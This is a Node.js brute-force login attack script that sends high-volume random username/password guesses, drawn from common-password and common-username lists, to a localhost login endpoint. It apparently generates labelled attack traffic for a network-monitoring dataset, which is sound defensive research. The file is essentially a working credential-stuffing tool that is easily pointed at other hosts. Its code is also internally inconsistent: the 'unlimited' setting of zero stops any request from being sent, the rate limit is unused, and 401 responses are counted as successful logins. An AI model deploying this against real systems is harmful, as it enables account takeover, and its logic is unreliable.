/**
 * Brute Force Attack Script
 * Generates brute force login attempts with different credentials
 * Sends unlimited concurrent requests to test network monitoring
 */

const http = require("http");

// Configuration
const TARGET_URL = "http://localhost:4000/api/auth/login";

// Brute force parameters
const CONCURRENT_REQUESTS = 100; // Number of simultaneous requests (reasonable limit to avoid crashes)
const TOTAL_REQUESTS = 0; // Total requests to send (0 = unlimited, runs until Ctrl+C)
const RATE_LIMIT = 500; // Requests per second (0 = unlimited - use 500 for high load)

// Common passwords for brute force
const COMMON_PASSWORDS = [
	"password",
	"123456",
	"password123",
	"admin",
	"root",
	"test",
	"guest",
	"12345678",
	"qwerty",
	"abc123",
	"monkey",
	"1234567",
	"letmein",
	"trustno1",
	"dragon",
	"baseball",
	"iloveyou",
	"master",
	"sunshine",
	"ashley",
	"bailey",
	"passw0rd",
	"shadow",
	"123123",
	"654321",
	"superman",
	"qazwsx",
	"michael",
	"football",
	"welcome",
	"jesus",
	"ninja",
	"mustang",
	"password1",
	"1234567890",
	"admin123",
	"root123",
	"toor",
	"pass",
	"1234",
	"qwerty123",
	"password12",
	"admin1234",
	"root1234",
	"test123",
	"guest123",
	"user",
	"user123",
	"demo",
	"demo123",
	"sample",
	"sample123",
	"default",
	"default123",
	"changeme",
	"secret",
];

// Common usernames/emails for brute force
const COMMON_EMAILS = [
	"admin",
	"root",
	"test",
	"user",
	"guest",
	"demo",
	"administrator",
	"admin@test.com",
	"root@test.com",
	"test@test.com",
	"user@test.com",
	"admin@example.com",
	"test@example.com",
	"user@example.com",
	"admin@admin.com",
	"test@test.com",
	"user@user.com",
	"guest@guest.com",
];

// Generate random payload for brute force
function getRandomPayload() {
	const email = COMMON_EMAILS[Math.floor(Math.random() * COMMON_EMAILS.length)];
	const password =
		COMMON_PASSWORDS[Math.floor(Math.random() * COMMON_PASSWORDS.length)];

	// Sometimes add numbers to emails
	const emailWithNumber =
		Math.random() > 0.5
			? email
			: email.replace("@", Math.floor(Math.random() * 1000) + "@");

	return {
		email: emailWithNumber,
		password: password,
	};
}

let totalSent = 0;
let totalSuccess = 0;
let totalErrors = 0;
let startTime = Date.now();

console.log("🔥 Starting Brute Force Attack");
console.log(`Target: ${TARGET_URL}`);
console.log(`Attack Type: Brute Force Login`);
console.log(
	`Credentials Pool: ${COMMON_EMAILS.length} emails × ${COMMON_PASSWORDS.length} passwords`
);
console.log(`Concurrent: Unlimited (no limit)`);
console.log(`Total Requests: ${TOTAL_REQUESTS}`);
console.log(`Rate Limit: ${RATE_LIMIT} req/s (unlimited)`);
console.log("");

// Create request function
function makeRequest() {
	if (totalSent >= TOTAL_REQUESTS) {
		return;
	}

	totalSent++;
	const payload = getRandomPayload(); // Generate random credentials for brute force
	const postData = JSON.stringify(payload);

	const options = {
		hostname: "localhost",
		port: 4000,
		path: "/api/auth/login",
		method: "POST",
		headers: {
			"Content-Type": "application/json",
			"Content-Length": Buffer.byteLength(postData),
		},
		timeout: 5000,
	};

	const req = http.request(options, (res) => {
		let data = "";

		res.on("data", (chunk) => {
			data += chunk;
		});

		res.on("end", () => {
			if (res.statusCode === 200 || res.statusCode === 401) {
				totalSuccess++;
			} else {
				totalErrors++;
			}

			// Immediately spawn new request if not reached limit (unlimited concurrency)
			if (totalSent < TOTAL_REQUESTS) {
				setImmediate(() => makeRequest()); // Fire immediately, no delay
			}
			checkCompletion();
		});
	});

	req.on("error", (err) => {
		totalErrors++;

		// Immediately spawn new request if not reached limit
		if (totalSent < TOTAL_REQUESTS) {
			setImmediate(() => makeRequest()); // Fire immediately, no delay
		}
		checkCompletion();
	});

	req.on("timeout", () => {
		req.destroy();
		totalErrors++;

		// Immediately spawn new request if not reached limit
		if (totalSent < TOTAL_REQUESTS) {
			setImmediate(() => makeRequest()); // Fire immediately, no delay
		}
		checkCompletion();
	});

	req.write(postData);
	req.end();
}

// Check if all requests are complete
function checkCompletion() {
	const completed = totalSuccess + totalErrors;
	if (completed >= TOTAL_REQUESTS) {
		const duration = ((Date.now() - startTime) / 1000).toFixed(2);
		const rps = (totalSent / duration).toFixed(2);

		console.log("");
		console.log("✅ Brute Force Attack Complete!");
		console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
		console.log(`Total Login Attempts: ${totalSent}`);
		console.log(`Successful Logins: ${totalSuccess}`);
		console.log(`Failed Attempts: ${totalErrors}`);
		console.log(`Duration: ${duration} seconds`);
		console.log(`Rate: ${rps} attempts/second`);
		console.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
		console.log("");
		console.log("💡 Network flows are being captured automatically!");
		console.log("   Wait 1-2 minutes, then check database:");
		console.log("   SELECT COUNT(*) FROM network_flows;");
		console.log(
			"   SELECT * FROM network_flows ORDER BY timestamp DESC LIMIT 20;"
		);
		console.log("");
		console.log("💡 Label the attack in database:");
		console.log(
			"   UPDATE network_flows SET attack_type = 'Brute Force', label = 'MALICIOUS' WHERE timestamp > NOW() - INTERVAL 10 MINUTE;"
		);
		console.log("");

		process.exit(0);
	}
}

// Progress reporter
setInterval(() => {
	const completed = totalSuccess + totalErrors;
	const progress = ((completed / TOTAL_REQUESTS) * 100).toFixed(1);
	const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);
	const currentRps = completed > 0 ? (completed / elapsed).toFixed(1) : "0";

	process.stdout.write(
		`\r📊 Progress: ${completed}/${TOTAL_REQUESTS} (${progress}%) | Success: ${totalSuccess} | Errors: ${totalErrors} | Rate: ${currentRps} req/s`
	);
}, 1000);

// Start brute force attack
console.log("🚀 Launching brute force attack...");
console.log(
	"⚠️  Generating high-volume login attempts with random credentials"
);
console.log("");

// Launch unlimited concurrent requests - fire as fast as possible
// Start with a large burst to maximize concurrency immediately
for (let i = 0; i < 5000 && totalSent < TOTAL_REQUESTS; i++) {
	makeRequest();
}
